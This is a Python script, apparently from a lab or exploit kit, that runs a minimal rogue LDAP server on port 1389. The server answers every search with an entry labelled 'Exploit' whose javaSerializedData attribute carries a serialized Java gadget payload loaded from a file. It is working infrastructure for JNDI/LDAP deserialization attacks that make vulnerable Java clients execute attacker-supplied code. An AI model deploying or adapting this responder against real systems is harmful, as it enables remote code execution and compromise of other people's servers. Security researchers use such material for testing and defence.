"""Minimal LDAP responder that serves a serialized gadget as javaSerializedData."""
import socket, threading

PAYLOAD = open("/payload/payload.ser", "rb").read()


def tlv(tag, val):
    l = len(val)
    if l < 128:
        return bytes([tag, l]) + val
    lb = l.to_bytes((l.bit_length() + 7) // 8, "big")
    return bytes([tag, 0x80 | len(lb)]) + lb + val


def read_msg(sock):
    hdr = sock.recv(2)
    if len(hdr) < 2:
        return None
    tag, l = hdr[0], hdr[1]
    if l & 0x80:
        lb = sock.recv(l & 0x7f)
        l = int.from_bytes(lb, "big")
    body = b""
    while len(body) < l:
        chunk = sock.recv(l - len(body))
        if not chunk:
            return None
        body += chunk
    return tag, body


def mid_of(body):
    l = body[1]
    return int.from_bytes(body[2:2 + l], "big"), body[2 + l:]


def resp(mid, op):
    return tlv(0x30, tlv(0x02, mid.to_bytes(1, "big")) + op)


def handle(conn):
    while True:
        msg = read_msg(conn)
        if not msg:
            break
        _, body = msg
        mid, rest = mid_of(body)
        op = rest[0]
        if op == 0x60:  # bind
            conn.sendall(resp(mid, tlv(0x61, tlv(0x0a, b"\x00") + tlv(0x04, b"") + tlv(0x04, b""))))
        elif op == 0x63:  # search
            attrs = tlv(0x30,
                        tlv(0x30, tlv(0x04, b"javaClassName") + tlv(0x31, tlv(0x04, b"Exploit")))
                        + tlv(0x30, tlv(0x04, b"javaSerializedData") + tlv(0x31, tlv(0x04, PAYLOAD))))
            conn.sendall(resp(mid, tlv(0x64, tlv(0x04, b"cn=a,dc=lab") + attrs)))
            conn.sendall(resp(mid, tlv(0x65, tlv(0x0a, b"\x00") + tlv(0x04, b"") + tlv(0x04, b""))))
        elif op == 0x42:  # unbind
            break
        else:
            conn.sendall(resp(mid, tlv(0x65, tlv(0x0a, b"\x00") + tlv(0x04, b"") + tlv(0x04, b""))))
    conn.close()


s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 1389))
s.listen(5)
print("ldap responder up", flush=True)
while True:
    c, _ = s.accept()
    threading.Thread(target=handle, args=(c,), daemon=True).start()
